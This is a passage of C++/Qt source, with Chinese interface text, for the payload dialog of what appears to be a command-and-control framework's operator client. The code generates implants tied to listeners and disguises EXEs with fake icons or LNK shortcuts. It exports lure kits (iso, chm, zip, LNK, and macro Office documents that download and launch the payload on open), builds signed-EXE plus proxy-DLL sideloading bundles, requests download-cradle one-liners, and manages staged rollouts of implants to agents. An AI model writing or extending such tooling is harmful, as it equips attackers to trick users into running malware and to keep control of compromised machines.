    connect(m_kitExportBtn, &QPushButton::clicked, this, &PayloadDialog::exportDelivery);
    exportRow->addWidget(m_kitExportBtn);

    m_kitExportSaveBtn = new QPushButton(tr("保存封装"), exportCard);
    m_kitExportSaveBtn->setObjectName(QStringLiteral("payloadKitExportSaveBtn"));
    m_kitExportSaveBtn->setFixedHeight(30);
    m_kitExportSaveBtn->setEnabled(false);
    connect(m_kitExportSaveBtn, &QPushButton::clicked, this, &PayloadDialog::saveDelivery);
    exportRow->addWidget(m_kitExportSaveBtn);
    exportCardLayout->addLayout(exportRow);

    auto* macroRow = new QHBoxLayout();
    macroRow->setSpacing(8);
    auto* macroLabel = new QLabel(tr("宏载荷 URL"), exportCard);
    macroLabel->setProperty("role", QStringLiteral("secondary"));
    macroRow->addWidget(macroLabel);
    m_kitMacroUrlEdit = new QLineEdit(exportCard);
    m_kitMacroUrlEdit->setObjectName(QStringLiteral("payloadKitMacroUrlEdit"));
    m_kitMacroUrlEdit->setFixedHeight(30);
    m_kitMacroUrlEdit->setPlaceholderText(tr("docm/xlsm 宏文档下载载荷的 http(s) URL（仅宏格式使用）"));
    macroRow->addWidget(m_kitMacroUrlEdit, 1);
    exportCardLayout->addLayout(macroRow);

    auto* exportHint = new QLabel(tr("chm/iso/iso_lnk/zip 使用所选载荷（未选时自动复用最近构建产物）与载荷文件名；zip 默认快捷方式名 Report.zip.lnk；lnk 使用 LNK 命令（文件名框留空 = 服务端默认）；docm/xlsm 使用“宏载荷 URL”与载荷文件名（文件名框留空 = update.exe），打开文档时由 VBA 宏下载并启动载荷。"), exportCard);
    exportHint->setProperty("role", QStringLiteral("muted"));
    exportHint->setWordWrap(true);
    exportCardLayout->addWidget(exportHint);
    root->addWidget(exportCard);

    auto* previewRow = new QHBoxLayout();
    previewRow->setSpacing(12);
    m_kitStatusLabel = new QLabel(tr("尚未生成素材包"), body);
    m_kitStatusLabel->setObjectName(QStringLiteral("payloadKitStatus"));
    m_kitStatusLabel->setProperty("role", QStringLiteral("secondary"));
    m_kitStatusLabel->setWordWrap(true);
    previewRow->addWidget(m_kitStatusLabel, 1);
    m_kitQrPreview = new QLabel(body);
    m_kitQrPreview->setObjectName(QStringLiteral("payloadKitQrPreview"));
    m_kitQrPreview->setProperty("role", QStringLiteral("thumbSurface"));
    m_kitQrPreview->setFixedSize(168, 168);
    m_kitQrPreview->setAlignment(Qt::AlignCenter);
    m_kitQrPreview->setText(tr("二维码预览"));
    previewRow->addWidget(m_kitQrPreview);
    root->addLayout(previewRow);
    root->addStretch(1);
}

void PayloadDialog::populateListeners() {
    m_listenerCombo->clear();
    if (!m_state) return;
    for (const core::Listener& l : m_state->listeners()) {
        const QString title = QStringLiteral("%1 (%2://%3:%4)")
                                  .arg(l.name.isEmpty() ? l.id : l.name,
                                       l.protocol,
                                       l.host,
                                       QString::number(l.port));
        m_listenerCombo->addItem(title, l.id);
    }
}

// setupSideloadTab builds the fourth tab: the white-plus-black sideload
// bundle via POST /api/payloads/sideload. The operator supplies an already
// signed host EXE and a compiled proxy DLL; the server validates the PE pair
// (same machine type, host is an EXE, proxy is a DLL), lists the host's
// imported DLL names, and zips host + proxy (named after the chosen import).
// Nothing is signed, renamed on disk, or executed here.
void PayloadDialog::setupSideloadTab(QWidget* page) {
    QWidget* body = wrapInScrollArea(page, QStringLiteral("payloadSideloadScroll"));
    auto* root = new QVBoxLayout(body);
    root->setContentsMargins(14, 12, 14, 12);
    root->setSpacing(10);

    auto* intro = new QLabel(tr("白加黑：由操作员提供已签名的宿主 EXE 与编译好的代理 DLL，服务端校验 PE 架构/位数后按宿主导入表命名代理 DLL 并打成 zip（不重签名、不内置任何带签名宿主，不落盘）。"), body);
    intro->setProperty("role", QStringLiteral("secondary"));
    intro->setWordWrap(true);
    root->addWidget(intro);

    auto* form = makeDialogForm(96);

    auto* hostRow = new QHBoxLayout();
    hostRow->setSpacing(8);
    m_sideloadHostEdit = new QLineEdit(body);
    m_sideloadHostEdit->setObjectName(QStringLiteral("payloadSideloadHostEdit"));
    m_sideloadHostEdit->setFixedHeight(30);
    m_sideloadHostEdit->setReadOnly(true);
    m_sideloadHostEdit->setPlaceholderText(tr("尚未选择带签名的宿主 EXE"));
    hostRow->addWidget(m_sideloadHostEdit, 1);
    m_sideloadHostBtn = new QPushButton(tr("选择宿主 EXE..."), body);
    m_sideloadHostBtn->setObjectName(QStringLiteral("payloadSideloadHostBtn"));
    m_sideloadHostBtn->setFixedHeight(30);
    connect(m_sideloadHostBtn, &QPushButton::clicked, this, &PayloadDialog::chooseSideloadHost);
    hostRow->addWidget(m_sideloadHostBtn);
    addFormLayoutRow(form, body, tr("宿主 EXE"), hostRow);

    auto* proxyRow = new QHBoxLayout();
    proxyRow->setSpacing(8);
    m_sideloadDllEdit = new QLineEdit(body);
    m_sideloadDllEdit->setObjectName(QStringLiteral("payloadSideloadProxyEdit"));
    m_sideloadDllEdit->setFixedHeight(30);
    m_sideloadDllEdit->setReadOnly(true);
    m_sideloadDllEdit->setPlaceholderText(tr("尚未选择代理 DLL"));
    proxyRow->addWidget(m_sideloadDllEdit, 1);
    m_sideloadDllBtn = new QPushButton(tr("选择代理 DLL..."), body);
    m_sideloadDllBtn->setObjectName(QStringLiteral("payloadSideloadProxyBtn"));
    m_sideloadDllBtn->setFixedHeight(30);
    connect(m_sideloadDllBtn, &QPushButton::clicked, this, &PayloadDialog::chooseSideloadProxy);
    proxyRow->addWidget(m_sideloadDllBtn);
    addFormLayoutRow(form, body, tr("代理 DLL"), proxyRow);

    m_sideloadProxyNameEdit = new QLineEdit(body);
    m_sideloadProxyNameEdit->setObjectName(QStringLiteral("payloadSideloadDllNameEdit"));
    m_sideloadProxyNameEdit->setFixedHeight(30);
    m_sideloadProxyNameEdit->setPlaceholderText(tr("留空 = 用宿主导入表中建议的 DLL 名（如 version.dll）"));
    addFormField(form, body, tr("伪装 DLL 名"), m_sideloadProxyNameEdit);
    root->addLayout(form);

    m_sideloadStatusLabel = new QLabel(tr("尚未生成白加黑素材包"), body);
    m_sideloadStatusLabel->setObjectName(QStringLiteral("payloadSideloadStatus"));
    m_sideloadStatusLabel->setProperty("role", QStringLiteral("secondary"));
    m_sideloadStatusLabel->setWordWrap(true);
    root->addWidget(m_sideloadStatusLabel);

    auto* actionRow = new QHBoxLayout();
    actionRow->setSpacing(8);
    m_sideloadGenerateBtn = new QPushButton(tr("生成白加黑素材包"), body);
    m_sideloadGenerateBtn->setObjectName(QStringLiteral("payloadSideloadGenerateBtn"));
    m_sideloadGenerateBtn->setProperty("variant", QStringLiteral("primary"));
    m_sideloadGenerateBtn->setFixedHeight(30);
    connect(m_sideloadGenerateBtn, &QPushButton::clicked, this, &PayloadDialog::generateSideload);
    actionRow->addWidget(m_sideloadGenerateBtn);
    m_sideloadSaveBtn = new QPushButton(tr("保存白加黑 zip"), body);
    m_sideloadSaveBtn->setObjectName(QStringLiteral("payloadSideloadSaveBtn"));
    m_sideloadSaveBtn->setFixedHeight(30);
    m_sideloadSaveBtn->setEnabled(false);
    connect(m_sideloadSaveBtn, &QPushButton::clicked, this, &PayloadDialog::saveSideload);
    actionRow->addWidget(m_sideloadSaveBtn);
    actionRow->addStretch(1);
    root->addLayout(actionRow);
    root->addStretch(1);
}

QString PayloadDialog::targetOs() const { return m_osCombo->currentText(); }
QString PayloadDialog::targetArch() const { return m_archCombo->currentText(); }
QString PayloadDialog::payloadFormat() const { return m_formatCombo->currentText(); }
QString PayloadDialog::disguiseAs() const {
    return m_disguiseCombo ? m_disguiseCombo->currentData().toString() : QString();
}
bool PayloadDialog::lnkDisguise() const {
    return m_lnkDisguiseCheck && m_lnkDisguiseCheck->isChecked();
}
void PayloadDialog::setDisguise(const QString& disguise) {
    if (!m_disguiseCombo) return;
    const QString wanted = disguise.trimmed().toLower();
    for (int i = 0; i < m_disguiseCombo->count(); ++i) {
        if (m_disguiseCombo->itemData(i).toString() == wanted) {
            m_disguiseCombo->setCurrentIndex(i);
            return;
        }
    }
}
void PayloadDialog::setLnkDisguise(bool enabled) {
    if (m_lnkDisguiseCheck) m_lnkDisguiseCheck->setChecked(enabled);
}
QString PayloadDialog::macroUrl() const {
    return m_kitMacroUrlEdit ? m_kitMacroUrlEdit->text().trimmed() : QString();
}
void PayloadDialog::setMacroUrl(const QString& url) {
    if (m_kitMacroUrlEdit) m_kitMacroUrlEdit->setText(url);
}
QString PayloadDialog::selectedListenerId() const { return m_listenerCombo->currentData().toString(); }
QString PayloadDialog::cradleText() const { return m_cradleEdit->toPlainText(); }
QString PayloadDialog::buildVersion() const { return m_buildVersionEdit->text().trimmed(); }
bool PayloadDialog::lastBuildReady() const { return m_lastBuildReady && !m_lastBuildId.isEmpty(); }
QString PayloadDialog::moduleHostWatchDir() const { return m_moduleHostWatchDirEdit->text().trimmed(); }

QStringList PayloadDialog::checkedModuleNames() const {
    QStringList names;
    for (int i = 0; i < m_moduleList->count(); ++i) {
        const QListWidgetItem* item = m_moduleList->item(i);
        if (item && item->checkState() == Qt::Checked) {
            names.append(item->data(Qt::UserRole).toString());
        }
    }
    return names;
}

QString PayloadDialog::selectedModules() const {
    if (m_moduleList->count() == 0) {
        return {}; // catalogue not loaded: let the server default to all
    }
    const QStringList names = checkedModuleNames();
    if (names.isEmpty()) {
        return QStringLiteral("core"); // explicit core-only build
    }
    return names.join(QLatin1Char(','));
}

void PayloadDialog::loadModules() {
    if (!m_api) return;
    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/api/generate/modules"),
               [self](const QByteArray& body, int status, const QString& err) {
                   if (!self) return;
                   if (status < 200 || status >= 300 || !err.isEmpty()) {
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       self->showErrorBanner(tr("加载模块目录失败：%1").arg(detail));
                       return;
                   }
                   bool ok = false;
                   const QJsonObject obj = unwrapJson(body, &ok);
                   if (!ok) return;
                   const QJsonValue modulesVal = obj.value(QStringLiteral("modules"));
                   if (modulesVal.isArray()) {
                       self->populateModules(modulesVal.toArray());
                   }
               });
}

void PayloadDialog::populateModules(const QJsonArray& modules) {
    m_moduleList->clear();
    m_moduleChecks.clear();
    for (const QJsonValue& v : modules) {
        if (!v.isObject()) continue;
        const QJsonObject m = v.toObject();
        const QString name = m.value(QStringLiteral("name")).toString();
        if (name.isEmpty()) continue;
        const QString title = m.value(QStringLiteral("title")).toString();
        const QString description = m.value(QStringLiteral("description")).toString();
        auto* item = new QListWidgetItem(title.isEmpty() ? name : QStringLiteral("%1 (%2)").arg(title, name));
        item->setData(Qt::UserRole, name);
        item->setFlags(item->flags() | Qt::ItemIsUserCheckable);
        item->setCheckState(Qt::Checked);
        if (!description.isEmpty()) item->setToolTip(description);
        m_moduleList->addItem(item);
    }
}

void PayloadDialog::refreshRollouts() {
    if (!m_api) return;
    const quint64 gen = ++m_rolloutsGen;
    if (m_refreshRolloutsBtn) m_refreshRolloutsBtn->setEnabled(false);
    if (m_rolloutStatusLabel) m_rolloutStatusLabel->setText(tr("正在加载 Rollouts..."));
    updateRolloutControls();
    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/api/rollouts"),
               [self, gen](const QByteArray& body, int status, const QString& err) {
                   if (!self || self->m_rolloutsGen != gen) return;
                   if (self->m_refreshRolloutsBtn) self->m_refreshRolloutsBtn->setEnabled(true);
                   if (status < 200 || status >= 300 || !err.isEmpty()) {
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       if (self->m_rolloutStatusLabel) self->m_rolloutStatusLabel->setText(tr("加载 Rollouts 失败：%1").arg(detail));
                       self->showErrorBanner(tr("加载 Rollouts 失败：%1").arg(detail));
                       self->updateRolloutControls();
                       return;
                   }
                   bool ok = false;
                   const QJsonObject obj = unwrapJson(body, &ok);
                   if (!ok) {
                       if (self->m_rolloutStatusLabel) self->m_rolloutStatusLabel->setText(tr("解析 Rollouts 响应失败"));
                       self->updateRolloutControls();
                       return;
                   }
                   const QJsonValue arr = obj.value(QStringLiteral("rollouts"));
                   if (arr.isArray()) {
                       self->populateRollouts(arr.toArray());
                   } else if (self->m_rolloutStatusLabel) {
                       self->m_rolloutStatusLabel->setText(tr("响应中未包含 rollouts"));
                   }
                   self->updateRolloutControls();
               });
}

void PayloadDialog::populateRollouts(const QJsonArray& rollouts) {
    if (!m_rolloutTable) return;
    const QString keepId = m_rolloutSelectedId;
    m_rolloutTable->setRowCount(0);
    for (const QJsonValue& v : rollouts) {
        if (!v.isObject()) continue;
        const QJsonObject ro = v.toObject();
        const int row = m_rolloutTable->rowCount();
        m_rolloutTable->insertRow(row);
        auto setCell = [this, row](int col, const QString& text) {
            auto* item = new QTableWidgetItem(text);
            m_rolloutTable->setItem(row, col, item);
        };
        setCell(0, extractJsonId(ro, QStringLiteral("id")));
        setCell(1, ro.value(QStringLiteral("name")).toString());
        setCell(2, ro.value(QStringLiteral("status")).toString());
        setCell(3, QString::number(ro.value(QStringLiteral("current_wave")).toInt()));
        setCell(4, QString::number(ro.value(QStringLiteral("max_failure_percent")).toInt()));
        setCell(5, ro.value(QStringLiteral("auto_rollback")).toBool() ? tr("是") : tr("否"));
        setCell(6, ro.value(QStringLiteral("created_at")).toString());
        if (QTableWidgetItem* idCell = m_rolloutTable->item(row, 0)) {
            idCell->setData(Qt::UserRole, extractJsonId(ro, QStringLiteral("id")));
            idCell->setToolTip(ro.value(QStringLiteral("reason")).toString());
        }
        if (QTableWidgetItem* statusCell = m_rolloutTable->item(row, 2)) {
            statusCell->setToolTip(ro.value(QStringLiteral("reason")).toString());
        }
    }
    if (m_rolloutStatusLabel) {
        const QString base = tr("共 %1 个 Rollout").arg(m_rolloutTable->rowCount());
        m_rolloutStatusLabel->setText(m_rolloutStatusNote.isEmpty() ? base : m_rolloutStatusNote + QStringLiteral(" · ") + base);
    }
    m_rolloutStatusNote.clear();
    // Re-select the previously selected rollout when it is still listed so a
    // post-action refresh keeps the operator's place (and button state).
    m_rolloutSelectedId.clear();
    m_rolloutSelectedStatus.clear();
    if (!keepId.isEmpty()) {
        selectRolloutById(keepId);
    }
    updateRolloutControls();
}

QString PayloadDialog::rolloutStatusText() const {
    return m_rolloutStatusLabel ? m_rolloutStatusLabel->text() : QString();
}

int PayloadDialog::rolloutAssignmentCount() const {
    return m_rolloutAssignmentsTable ? m_rolloutAssignmentsTable->rowCount() : 0;
}

void PayloadDialog::selectRolloutById(const QString& id) {
    if (!m_rolloutTable) return;
    for (int row = 0; row < m_rolloutTable->rowCount(); ++row) {
        const QTableWidgetItem* item = m_rolloutTable->item(row, 0);
        if (!item) continue;
        if (item->text() == id || item->data(Qt::UserRole).toString() == id) {
            m_rolloutSelectedId = id;
            m_rolloutSelectedStatus = m_rolloutTable->item(row, 2) ? m_rolloutTable->item(row, 2)->text() : QString();
            m_rolloutTable->selectRow(row);
            m_rolloutTable->setCurrentCell(row, 0);
            updateRolloutControls();
            return;
        }
    }
    m_rolloutSelectedId.clear();
    m_rolloutSelectedStatus.clear();
    updateRolloutControls();
}

void PayloadDialog::updateRolloutControls() {
    const bool has = !m_rolloutSelectedId.isEmpty() && !m_rolloutActionBusy;
    const QString st = m_rolloutSelectedStatus;
    if (m_rolloutDetailBtn) m_rolloutDetailBtn->setEnabled(has);
    if (m_rolloutPauseBtn) m_rolloutPauseBtn->setEnabled(has && st == QLatin1String("running"));
    if (m_rolloutResumeBtn) m_rolloutResumeBtn->setEnabled(has && st == QLatin1String("paused"));
    if (m_rolloutCancelBtn) m_rolloutCancelBtn->setEnabled(has && (st == QLatin1String("running") || st == QLatin1String("paused")));
    if (m_rolloutRollbackBtn) m_rolloutRollbackBtn->setEnabled(has && st != QLatin1String("rolled_back"));
}

void PayloadDialog::postRolloutAction(const QString& verb, const QString& doneLabel) {
    if (!m_api || m_rolloutSelectedId.isEmpty() || m_rolloutActionBusy) return;
    const QString id = m_rolloutSelectedId;
    m_rolloutActionBusy = true;
    updateRolloutControls();
    if (m_rolloutStatusLabel) m_rolloutStatusLabel->setText(tr("正在%1 Rollout %2...").arg(doneLabel, id));
    QPointer<PayloadDialog> self(this);
    m_api->postJson(QStringLiteral("/api/rollouts/%1/%2").arg(QString::fromLatin1(QUrl::toPercentEncoding(id)),
                                                              QString::fromLatin1(QUrl::toPercentEncoding(verb))), QJsonObject{},
                    [self, verb, doneLabel, id](const QByteArray& body, int status, const QString& err) {
                        if (!self) return;
                        self->m_rolloutActionBusy = false;
                        if (status < 200 || status >= 300 || !err.isEmpty()) {
                            QString detail = err;
                            bool parsed = false;
                            const QJsonObject obj = unwrapJson(body, &parsed);
                            if (parsed) {
                                const QString serverMsg = obj.value(QStringLiteral("error")).toString();
                                if (!serverMsg.isEmpty()) detail = serverMsg;
                            }
                            if (detail.isEmpty()) detail = QStringLiteral("HTTP %1").arg(status);
                            if (self->m_rolloutStatusLabel) self->m_rolloutStatusLabel->setText(tr("%1 Rollout 失败：%2").arg(doneLabel, detail));
                            self->showErrorBanner(tr("%1 Rollout 失败：%2").arg(doneLabel, detail));
                            self->updateRolloutControls();
                            return;
                        }
                        bool ok = false;
                        const QJsonObject obj = unwrapJson(body, &ok);
                        QString newStatus;
                        if (ok) {
                            const QJsonObject ro = obj.value(QStringLiteral("rollout")).toObject();
                            newStatus = ro.value(QStringLiteral("status")).toString();
                        }
                        self->clearErrorBanner();
                        // The follow-up refresh repopulates the table; the note
                        // is rendered together with the row count so the action
                        // result is not lost to the list refresh.
                        self->m_rolloutStatusNote = newStatus.isEmpty()
                                                        ? tr("已%1 Rollout %2").arg(doneLabel, id)
                                                        : tr("已%1 Rollout %2（当前状态：%3）").arg(doneLabel, id, newStatus);
                        if (self->m_rolloutStatusLabel) self->m_rolloutStatusLabel->setText(self->m_rolloutStatusNote);
                        if (self->m_rolloutTable) {
                            // Keep the row selected by id; refreshRepopulates and re-selects it.
                            self->m_rolloutSelectedId = id;
                        }
                        self->refreshRollouts();
                    });
}

void PayloadDialog::pauseSelectedRollout() { postRolloutAction(QStringLiteral("pause"), tr("暂停")); }
void PayloadDialog::resumeSelectedRollout() { postRolloutAction(QStringLiteral("resume"), tr("继续")); }
void PayloadDialog::cancelSelectedRollout() { postRolloutAction(QStringLiteral("cancel"), tr("取消")); }
void PayloadDialog::rollbackSelectedRollout() { postRolloutAction(QStringLiteral("rollback"), tr("回滚")); }

void PayloadDialog::loadRolloutDetail() {
    if (!m_api || m_rolloutSelectedId.isEmpty() || !m_rolloutAssignmentsTable) return;
    const QString id = m_rolloutSelectedId;
    const quint64 gen = ++m_rolloutDetailGen;
    if (m_rolloutAssignmentsLabel) m_rolloutAssignmentsLabel->setText(tr("正在读取 Rollout %1 的分配...").arg(id));
    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/api/rollouts/%1").arg(QString::fromLatin1(QUrl::toPercentEncoding(id))),
               [self, id, gen](const QByteArray& body, int status, const QString& err) {
                   if (!self || !self->m_rolloutAssignmentsTable || self->m_rolloutDetailGen != gen) return;
                   if (status < 200 || status >= 300 || !err.isEmpty()) {
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       if (self->m_rolloutAssignmentsLabel) self->m_rolloutAssignmentsLabel->setText(tr("加载 Rollout 分配失败：%1").arg(detail));
                       self->showErrorBanner(tr("加载 Rollout 分配失败：%1").arg(detail));
                       return;
                   }
                   bool ok = false;
                   const QJsonObject obj = unwrapJson(body, &ok);
                   if (!ok) {
                       if (self->m_rolloutAssignmentsLabel) self->m_rolloutAssignmentsLabel->setText(tr("解析 Rollout 分配响应失败"));
                       return;
                   }
                   self->clearErrorBanner();
                   const QJsonArray asg = obj.value(QStringLiteral("assignments")).toArray();
                   auto* table = self->m_rolloutAssignmentsTable;
                   table->setRowCount(0);
                   int succeeded = 0, failed = 0, skipped = 0, pending = 0;
                   for (const QJsonValue& v : asg) {
                       if (!v.isObject()) continue;
                       const QJsonObject a = v.toObject();
                       const int row = table->rowCount();
                       table->insertRow(row);
                       auto setCell = [table, row](int col, const QString& text) {
                           table->setItem(row, col, new QTableWidgetItem(text));
                       };
                       const int wave = a.value(QStringLiteral("wave")).toInt();
                       setCell(0, wave > 0 ? QString::number(wave) : QStringLiteral("—"));
                       setCell(1, a.value(QStringLiteral("agent_id")).toString());
                       const QString ast = a.value(QStringLiteral("status")).toString();
                       setCell(2, ast);
                       setCell(3, a.value(QStringLiteral("from_version")).toString());
                       setCell(4, a.value(QStringLiteral("target_version")).toString());
                       setCell(5, a.value(QStringLiteral("detail")).toString());
                       if (QTableWidgetItem* cell = table->item(row, 5)) cell->setToolTip(cell->text());
                       if (ast == QLatin1String("succeeded")) succeeded++;
                       else if (ast == QLatin1String("failed") || ast == QLatin1String("rolled_back")) failed++;
                       else if (ast == QLatin1String("skipped")) skipped++;
                       else pending++;
                   }
                   if (self->m_rolloutAssignmentsLabel) {
                       self->m_rolloutAssignmentsLabel->setText(
                           tr("Rollout %1：%2 条分配（成功 %3 / 失败或回滚 %4 / 跳过 %5 / 待处理 %6）")
                               .arg(id).arg(asg.size()).arg(succeeded).arg(failed).arg(skipped).arg(pending));
                   }
               });
}

void PayloadDialog::generatePayload() {
    if (!m_api) return;
    const QString listenerId = selectedListenerId();
    if (listenerId.isEmpty()) {
        showErrorBanner(tr("请先选择监听器"));
        return;
    }

    clearErrorBanner();
    const QString os = targetOs();
    const QString fmt = payloadFormat();
    QString endpoint = QStringLiteral("/generate/%1").arg(fmt);
    if (os == QLatin1String("linux") && (fmt == QLatin1String("exe") || fmt == QLatin1String("elf"))) {
        endpoint = QStringLiteral("/generate/linux");
    }

    QUrlQuery form;
    form.addQueryItem(QStringLiteral("listener_id"), listenerId);
    form.addQueryItem(QStringLiteral("architecture"), targetArch());
    if (!m_profileEdit->text().trimmed().isEmpty()) {
        form.addQueryItem(QStringLiteral("profile"), m_profileEdit->text().trimmed());
    }
    if (!m_filenameEdit->text().trimmed().isEmpty()) {
        form.addQueryItem(QStringLiteral("filename"), m_filenameEdit->text().trimmed());
    }
    if (!buildVersion().isEmpty()) {
        form.addQueryItem(QStringLiteral("build_version"), buildVersion());
    }
    if (!moduleHostWatchDir().isEmpty()) {
        form.addQueryItem(QStringLiteral("module_host_watch_dir"), moduleHostWatchDir());
    }
    const QString modules = selectedModules();
    if (!modules.isEmpty()) {
        form.addQueryItem(QStringLiteral("modules"), modules);
    }
    // Disguise and LNK bundling are Windows-EXE-only server features; the
    // controls are disabled for other targets, so their stale selection must
    // not travel with the request either (a DLL build would otherwise pick up
    // a ZIP icon, and Linux builds an invalid field).
    const bool windowsExe = os == QLatin1String("windows") && fmt == QLatin1String("exe");
    const QString disguise = windowsExe ? disguiseAs() : QString{};
    if (!disguise.isEmpty()) {
        form.addQueryItem(QStringLiteral("disguise_as"), disguise);
    }
    if (windowsExe && lnkDisguise()) {
        form.addQueryItem(QStringLiteral("lnk_disguise"), QStringLiteral("true"));
    }

    const QString requestedName = m_filenameEdit->text().trimmed();
    m_lastBuildName = requestedName.isEmpty() ? QStringLiteral("payload.%1").arg(fmt) : requestedName;
    if (m_kitPayloadFromBuild) {
        // Bytes pulled from the previous build belong to the previous build:
        // a fresh build starts from "no payload" until its own download lands.
        m_kitPayloadBytes.clear();
        m_kitPayloadFromBuild = false;
        if (m_kitPayloadNameEdit && m_kitPayloadNameEdit->text().trimmed() == m_kitAutoPayloadName) {
            m_kitPayloadNameEdit->clear();
        }
        m_kitAutoPayloadName.clear();
    }
    m_generateBtn->setEnabled(false);
    m_downloadBtn->setEnabled(false);
    m_pollTimer->stop();
    m_pollInFlight = false;
    m_lastBuildId.clear();
    m_lastBuildReady = false;
    m_buildStatusLabel->setText(tr("状态：正在提交构建任务..."));

    QPointer<PayloadDialog> self(this);
    m_api->postRaw(endpoint,
                   form.toString(QUrl::FullyEncoded).toUtf8().replace("+", "%2B"),
                   QStringLiteral("application/x-www-form-urlencoded"),
                   [self](const QByteArray& body, int status, const QString& err) {
                       if (!self) return;
                       self->m_generateBtn->setEnabled(true);
                       if (status < 200 || status >= 300 || !err.isEmpty()) {
                           const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                           self->m_buildStatusLabel->setText(tr("状态：构建请求失败"));
                           self->showErrorBanner(tr("载荷构建失败：%1").arg(detail));
                           return;
                       }
                       bool ok = false;
                       const QJsonObject obj = unwrapJson(body, &ok);
                       if (!ok) {
                           self->showErrorBanner(tr("解析构建响应失败"));
                           return;
                       }
                       const QString buildId = extractJsonId(obj, QStringLiteral("build_id"));
                        if (!buildId.isEmpty()) {
                            self->m_lastBuildId = buildId;
                            const QString bStatus = obj.value(QStringLiteral("status")).toString().toLower();
                            if (bStatus == QLatin1String("completed") ||
                                bStatus == QLatin1String("ready") ||
                                bStatus == QLatin1String("success")) {
                                self->m_lastBuildReady = true;
                                self->m_buildStatusLabel->setText(tr("状态：构建完成 (ID: %1)").arg(buildId));
                                self->m_downloadBtn->setEnabled(true);
                            } else {
                                self->m_lastBuildReady = false;
                                self->m_buildStatusLabel->setText(tr("状态：构建中 (ID: %1)...").arg(buildId));
                                self->m_downloadBtn->setEnabled(false);
                                self->m_pollTimer->start();
                           }
                           emit self->buildSubmitted(buildId);
                       } else if (obj.contains(QStringLiteral("code")) ||
                                  obj.contains(QStringLiteral("script")) ||
                                  obj.contains(QStringLiteral("command"))) {
                           QString script = obj.value(QStringLiteral("code")).toString();
                           if (script.isEmpty()) script = obj.value(QStringLiteral("script")).toString();
                           if (script.isEmpty()) script = obj.value(QStringLiteral("command")).toString();
                           self->m_cradleEdit->setPlainText(script);
                           self->m_buildStatusLabel->setText(tr("状态：已生成脚本"));
                       } else {
                           self->m_buildStatusLabel->setText(tr("状态：已提交"));
                       }
                   });
}

void PayloadDialog::pollBuildStatus() {
    if (!m_api || m_lastBuildId.isEmpty()) {
        m_pollTimer->stop();
        return;
    }
    if (m_pollInFlight) {
        return;
    }
    m_pollInFlight = true;
    const QString buildId = m_lastBuildId;
    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/generate/builds/%1").arg(QString::fromLatin1(QUrl::toPercentEncoding(buildId))),
               [self, buildId](const QByteArray& body, int status, const QString& err) {
                   if (!self) return;
                   // A poll response for an older build must never update the
                   // state of a newer submission: the operator may have started
                   // build B while this request for A was still in flight.
                   if (self->m_lastBuildId != buildId) {
                       return;
                   }
                   self->m_pollInFlight = false;
                   if (status < 200 || status >= 300 || !err.isEmpty()) {
                       self->m_pollTimer->stop();
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       self->showErrorBanner(tr("查询构建进度失败：%1").arg(detail));
                       return;
                   }
                   bool ok = false;
                   const QJsonObject obj = unwrapJson(body, &ok);
                   if (!ok) return;
                   const QString bStatus = obj.value(QStringLiteral("status")).toString().toLower();
                       if (bStatus == QLatin1String("success") ||
                           bStatus == QLatin1String("completed") ||
                           bStatus == QLatin1String("ready")) {
                           self->m_pollTimer->stop();
                            self->m_lastBuildReady = true;
                           self->m_buildStatusLabel->setText(tr("状态：构建完成 (ID: %1)").arg(buildId));
                           self->m_downloadBtn->setEnabled(true);
                       } else if (bStatus == QLatin1String("failed") || bStatus == QLatin1String("error")) {
                           self->m_pollTimer->stop();
                            self->m_lastBuildReady = false;
                           const QString bErr = obj.value(QStringLiteral("error")).toString();
                       self->m_buildStatusLabel->setText(tr("状态：构建失败"));
                       self->showErrorBanner(bErr.isEmpty() ? tr("构建失败") : bErr);
                   }
               });
}

void PayloadDialog::generateOneLiner() {
    if (!m_api) return;
    const QString listenerId = selectedListenerId();
    if (listenerId.isEmpty()) {
        showErrorBanner(tr("请先选择监听器"));
        return;
    }

    clearErrorBanner();
    QUrlQuery form;
    form.addQueryItem(QStringLiteral("listener_id"), listenerId);
    const QString payloadType = (targetOs() == QLatin1String("linux")) ? QStringLiteral("linux") : payloadFormat();
    form.addQueryItem(QStringLiteral("payload_type"), payloadType);
    form.addQueryItem(QStringLiteral("architecture"), targetArch());
    if (!m_profileEdit->text().trimmed().isEmpty()) {
        form.addQueryItem(QStringLiteral("profile"), m_profileEdit->text().trimmed());
    }

    QPointer<PayloadDialog> self(this);
    m_api->postRaw(QStringLiteral("/generate/one-liner"),
                   form.toString(QUrl::FullyEncoded).toUtf8().replace("+", "%2B"),
                   QStringLiteral("application/x-www-form-urlencoded"),
                   [self](const QByteArray& body, int status, const QString& err) {
                       if (!self) return;
                       if (status < 200 || status >= 300 || !err.isEmpty()) {
                           const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                           self->showErrorBanner(tr("生成下载指令失败：%1").arg(detail));
                           return;
                       }
                       bool ok = false;
                       const QJsonObject obj = unwrapJson(body, &ok);
                       if (!ok) {
                           self->showErrorBanner(tr("解析下载指令响应失败"));
                           return;
                       }
                       QString cmd;
                       const QJsonValue typesVal = obj.value(QStringLiteral("types"));
                       if (typesVal.isArray()) {
                           const QJsonArray arr = typesVal.toArray();
                           for (const QJsonValue& item : arr) {
                               if (item.isObject()) {
                                   const QString c = item.toObject().value(QStringLiteral("command")).toString();
                                   if (!c.isEmpty()) {
                                       cmd = c;
                                       break;
                                   }
                               } else if (item.isString() && !item.toString().isEmpty()) {
                                   cmd = item.toString();
                                   break;
                               }
                           }
                       } else if (typesVal.isObject()) {
                           const QJsonObject typesObj = typesVal.toObject();
                           for (const char* preferred : {"powershell", "ps1", "curl", "wget", "bash", "sh"}) {
                               const QString v = typesObj.value(QString::fromLatin1(preferred)).toString();
                               if (!v.isEmpty()) {
                                   cmd = v;
                                   break;
                               }
                           }
                           if (cmd.isEmpty()) {
                               for (auto it = typesObj.constBegin(); it != typesObj.constEnd(); ++it) {
